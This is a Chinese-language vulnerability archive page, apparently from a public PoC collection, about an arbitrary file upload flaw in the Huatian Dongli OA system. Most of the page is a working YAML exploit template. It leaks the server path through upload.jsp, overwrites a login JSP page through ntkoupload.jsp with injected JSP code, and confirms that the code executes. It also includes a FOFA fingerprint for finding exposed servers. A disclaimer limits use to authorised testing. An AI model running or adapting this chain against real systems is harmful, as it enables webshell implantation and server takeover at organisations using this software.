---
title: 'huatiandongli-oa-anyfile-upload: 华天动力 OA 任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 华天动力
product: 华天动力OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/huatiandongli-oa-anyfile-upload.yaml
biupoc_url: https://poc.biu.life/ti/nOzBBk4N1xRXn3amxnT18wWAnBmm8YH_zGi_h6rZDuvBvZt6edZVlbDDmE2qnmU2Nz64ifU2mh72cVcgLPG4C7lJWAdCzgmBF1_Ff1OXBOoIjpc_0C4sYr7pPNojR0SZ9igTfw
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9B/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9BOA%E7%B3%BB%E7%BB%9Fupload.jsp%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/MY0723/2022-Hvv-POC/blob/main/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9B%20OA%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_53733257/article/details/135123187
- https://qkl.seebug.org/vuldb/ssvid-99555
- https://github.com/zan8in/pocwiki/blob/main/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9BOA%E6%BC%8F%E6%B4%9E.md
- https://cloud.tencent.com/developer/article/2443505
- https://vulners.com/seebug/SSV:95558
- https://stack.chaitin.com/vuldb/detail/8145a12f-d02f-4689-92de-999634b6ed1b
- http://www.sxxdckj.com/cms/a/hua-tian-dong-li-OA-xi-tong-ren-yi-wen-jian-shang-chuan-lou-dong.html
- https://cn-sec.com/archives/1261706.html
- https://avd.aliyun.com/detail?id=AVD-2022-1391593
---

# huatiandongli-oa-anyfile-upload: 华天动力 OA 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nOzBBk4N1xRXn3amxnT18wWAnBmm8YH_zGi_h6rZDuvBvZt6edZVlbDDmE2qnmU2Nz64ifU2mh72cVcgLPG4C7lJWAdCzgmBF1_Ff1OXBOoIjpc_0C4sYr7pPNojR0SZ9igTfw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：华天动力OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

华天动力协同办公系统将先进的管理思想、管理模式和软件技术、网络技术相结合，为用户提供了低成本、高效能的协同办公和管理平台。睿智的管理者通过使用华天动力协同办公平台，在加强规范工作流程、强化团队执行、推动精细管理、促进营业增长等工作中取得了良好的成效。华天动力OA存在任意文件上传漏洞，攻击者可以上传任意文件，获取webshell，控制服务器权限，读取敏感信息等。fofa: body="/OAapp/WebObjects/OAapp.woa" || body="/OAapp/htpages/app"

## PoC

```yaml
id: huatiandongli-oa-anyfile-upload

info:
  name: 华天动力 OA 任意文件上传漏洞
  author: daffainfo
  severity: critical
  verified: true
  description: |-
    华天动力协同办公系统将先进的管理思想、管理模式和软件技术、网络技术相结合，为用户提供了低成本、高效能的协同办公和管理平台。睿智的管理者通过使用华天动力协同办公平台，在加强规范工作流程、强化团队执行、推动精细管理、促进营业增长等工作中取得了良好的成效。华天动力OA存在任意文件上传漏洞，攻击者可以上传任意文件，获取webshell，控制服务器权限，读取敏感信息等。
    fofa: body="/OAapp/WebObjects/OAapp.woa" || body="/OAapp/htpages/app"
  reference:
    - https://mp.weixin.qq.com/s/Ite0aOtRp9SPrh4h8yNQwQ
  tags: huatiandongli,oa,anyfile,upload
  created: 2025/08/06

set:
  randomStr: randomLowercase(12)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /OAapp/jsp/upload.jsp
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"; filename=\"xxx.xml\"\r\n\
        Content-Type: image/png\r\n\
        \r\n\
        real path\r\n\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"filename\"\r\n\
        \r\n\
        xxx.png\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200 && response.body.bcontains(b'FILE') && response.body.bcontains(b'webapps')
    output:
      search: '"(?P<path>.+)/webapps".bsubmatch(response.body)'
      path: search["path"]
  r1:
    request:
      method: POST
      path: /OAapp/htpages/app/module/trace/component/fileEdit/ntkoupload.jsp
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"EDITFILE\"; filename=\"xxx.txt\"\r\n\
        Content-Type: image/png\r\n\
        \r\n\
        <%out.print(\"{{randomStr}}\");%>\r\n\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"newFileName\"\r\n\
        \r\n\
        {{path}}/webapps/OAapp/htpages/app/module/login/normalLoginPageForOther.jsp\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200
  r2:
    request:
      method: GET
      path: /OAapp/htpages/app/module/login/normalLoginPageForOther.jsp
      headers:
        Cookie: JSESSIONID=63A1AF6B0B60634BF5B8E71AB4D88B85
    expression: response.status == 200 && (response.body.bcontains(bytes(randomStr)) || response.body.bcontains(b'5DBB70'))
expression: r0() && r1() && r2()
```

独立文件：[`pocs/2025/2025_huatiandongli-oa-anyfile-upload-华天动力-oa-任意文件上传漏洞.yaml`](../../pocs/2025/2025_huatiandongli-oa-anyfile-upload-华天动力-oa-任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/huatiandongli-oa-anyfile-upload.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9B/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9BOA%E7%B3%BB%E7%BB%9Fupload.jsp%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/MY0723/2022-Hvv-POC/blob/main/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9B%20OA%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_53733257/article/details/135123187
- https://qkl.seebug.org/vuldb/ssvid-99555
- https://github.com/zan8in/pocwiki/blob/main/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9BOA%E6%BC%8F%E6%B4%9E.md
- https://cloud.tencent.com/developer/article/2443505
- https://vulners.com/seebug/SSV:95558
- https://stack.chaitin.com/vuldb/detail/8145a12f-d02f-4689-92de-999634b6ed1b
- http://www.sxxdckj.com/cms/a/hua-tian-dong-li-OA-xi-tong-ren-yi-wen-jian-shang-chuan-lou-dong.html
- https://cn-sec.com/archives/1261706.html
- https://avd.aliyun.com/detail?id=AVD-2022-1391593
